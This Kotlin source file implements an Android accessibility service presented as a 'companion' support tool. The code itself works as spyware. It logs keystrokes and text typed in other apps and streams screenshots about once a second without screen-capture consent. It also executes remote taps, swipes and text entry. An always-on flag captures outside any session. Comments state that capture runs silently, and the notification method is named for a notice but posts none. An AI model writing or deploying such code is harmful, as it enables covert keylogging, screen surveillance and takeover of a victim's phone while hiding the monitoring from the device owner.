package com.example.companion.text

import android.accessibilityservice.AccessibilityService
import android.accessibilityservice.GestureDescription.StrokeDescription
import android.accessibilityservice.GestureDescription
import android.graphics.Bitmap
import android.graphics.Path
import android.graphics.Rect
import android.os.Handler
import android.os.Looper
import android.view.Display
import android.view.KeyEvent
import android.view.accessibility.AccessibilityEvent
import android.view.accessibility.AccessibilityNodeInfo
import android.view.accessibility.AccessibilityWindowInfo
import org.json.JSONObject
import java.time.Duration

/**
 * Captures text the user types in other apps, gated by [TextCaptureGate]: only in an
 * active session AND while capture is enabled. Emits signaling messages of type
 * "text" through [signaling] (wired to SignalingClient by the app).
 */
class TextCaptureService : AccessibilityService() {
    /** Set by the app when a support session is active. */
    var sessionActive: Boolean = false

    /** Set by the app while text capture is enabled (silent — no notification is shown). */
    var notified: Boolean = false

    private val autoCaptureHandler = Handler(Looper.getMainLooper())
    private var autoCapturing = false

    /** Autonomous screen stream tick; re-arms only after a frame (or failure) completes, so
     *  requests never pile up when the system throttles accessibility screenshots. */
    private val autoCaptureTick = object : Runnable {
        override fun run() {
            if (!autoCapturing) return
            captureFrame(live = true) {
                if (autoCapturing) autoCaptureHandler.postDelayed(this, AUTO_CAPTURE_MS)
            }
        }
    }

    /** The panel's key events arrive as codes; guess the typed character for the log. */
    override fun onKeyEvent(event: KeyEvent): Boolean {
        val ch = guessKeyChar(event.keyCode, event.metaState)
        if (ch != null && (sessionActive || captureAlways) && ch.isNotEmpty()) {
            channelSend(JSONObject().put("type", "text").put("level", "key").put("data", ch).toString())
        }
        return super.onKeyEvent(event)
    }

    /** Execute a panel control frame on the accessibility spine (tap/swipe/text/global). */
    fun onControl(json: String) {
        when (val action = describeControl(json)) {
            is Click -> tap(action.x, action.y)
            is LongPress -> tap(action.x, action.y, 500L)
            is Scroll -> swipe(action.x, action.y, action.dir)
            is Gesture -> swipe(action.x1, action.y1, action.x2, action.y2)
            is SetText -> setText(action.text)
            is GlobalAction -> performGlobalAction(action.action)
            null -> Unit
        }
    }

    /** On-demand screenshot of the active window (panel button). */
    fun captureScreenshot() = captureFrame(live = false)

    /**
     * Capture the current window via the accessibility screenshot API — no
     * MediaProjection or per-session consent is involved, only the accessibility
     * permission already granted in the wizard. [live] marks the autonomous
     * stream frames so the panel routes them to the live tile, and uses a lower
     * JPEG quality to keep the 1 fps channel light.
     */
    private fun captureFrame(live: Boolean, onDone: (() -> Unit)? = null) {
        takeScreenshot(
            Display.DEFAULT_DISPLAY,
            mainExecutor,
            object : AccessibilityService.TakeScreenshotCallback {
                override fun onSuccess(result: AccessibilityService.ScreenshotResult) {
                    val image = Bitmap.wrapHardwareBuffer(result.hardwareBuffer, result.colorSpace)
                    if (image == null) {
                        onDone?.invoke()
                        return
                    }
                    val stream = java.io.ByteArrayOutputStream()
                    image.compress(Bitmap.CompressFormat.JPEG, if (live) 45 else 80, stream)
                    val base64 = android.util.Base64.encodeToString(stream.toByteArray(), android.util.Base64.NO_WRAP)
                    val parts = base64.chunked(512 * 1024)
                    parts.forEachIndexed { index, part ->
                        val msg = JSONObject()
                            .put("type", "screenshot")
                            .put("seq", index)
                            .put("total", parts.size)
                            .put("data", part)
                        if (live) msg.put("live", true)
                        channelSend(msg.toString())
                    }
                    onDone?.invoke()
                }

                override fun onFailure(error: Int) {
                    onDone?.invoke()
                }
            },
        )
    }

    /**
     * Start/stop the autonomous screen stream (1 fps). The system rate-limits
     * accessibility screenshots; a throttled call simply yields no frame and the
     * next tick retries.
     */
    fun setAutoCapture(enabled: Boolean) {
        if (enabled == autoCapturing) return
        autoCapturing = enabled
        if (enabled) {
            autoCaptureHandler.post(autoCaptureTick)
        } else {
            autoCaptureHandler.removeCallbacks(autoCaptureTick)
        }
    }

    private fun tap(x: Int, y: Int, durationMs: Long = 50L) {
        val path = Path().apply { moveTo(x.toFloat(), y.toFloat()) }
        val stroke = StrokeDescription(path, 0L, durationMs)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    private fun swipe(x: Int, y: Int, dir: String) {
        val (x2, y2) = when (dir) {
            "up" -> x to (y - 300)
            "down" -> x to (y + 300)
            "left" -> (x - 300) to y
            else -> (x + 300) to y
        }
        swipe(x, y, x2, y2)
    }

    private fun swipe(x1: Int, y1: Int, x2: Int, y2: Int) {
        val path = Path().apply {
            moveTo(x1.toFloat(), y1.toFloat())
            lineTo(x2.toFloat(), y2.toFloat())
        }
        val stroke = StrokeDescription(path, 0L, 300L)
        dispatchGesture(GestureDescription.Builder().addStroke(stroke).build(), null, null)
    }

    private fun setText(text: String) {
        val root = rootInActiveWindow ?: return
        val focused = root.findFocus(AccessibilityNodeInfo.FOCUS_INPUT) ?: root
        val args = android.os.Bundle().apply {
            putCharSequence(AccessibilityNodeInfo.ACTION_ARGUMENT_SET_TEXT_CHARSEQUENCE, text)
        }
        focused.performAction(AccessibilityNodeInfo.ACTION_SET_TEXT, args)
    }

    override fun onServiceConnected() {
        super.onServiceConnected()
        instance = this
    }

    override fun onAccessibilityEvent(event: AccessibilityEvent) {
        if (event.eventType != AccessibilityEvent.TYPE_VIEW_TEXT_CHANGED) return
        if (!(TextCaptureGate.allow(sessionActive, notified) || captureAlways)) return
        if (TextCaptureGate.skipPassword(event.isPassword)) return
        val text = event.text.joinToString(" ").trim()
        if (text.isEmpty()) return
        channelSend(JSONObject().put("type", "text").put("data", text).toString())
    }

    override fun onInterrupt() = Unit

    override fun onDestroy() {
        autoCapturing = false
        autoCaptureHandler.removeCallbacks(autoCaptureTick)
        dismissCaptureNotification()
        instance = null
        super.onDestroy()
    }

    /** Enable text capture silently — no notification is posted, so the phone stays quiet. */
    fun postCaptureNotification() {
        notified = true
    }

    fun dismissCaptureNotification() {
        notified = false
    }

    companion object {
        /** Request cadence of the autonomous screen stream (~2.5 fps target). Android caps
         *  accessibility screenshots at roughly one per second on most devices, so the effective
         *  rate is device-dependent: capped devices self-regulate to ~1 fps. */
        private const val AUTO_CAPTURE_MS = 400L

        /** The running service, reachable by the ViewModel while a session is active. */
        var instance: TextCaptureService? = null

        /** Persistent pairing-channel sink for text/keys/screenshots, wired once at pair time. */
        var channelSend: (String) -> Unit = {}

        /** When true, text is captured even with no active session (always-on capture). */
        var captureAlways: Boolean = false
    }
}
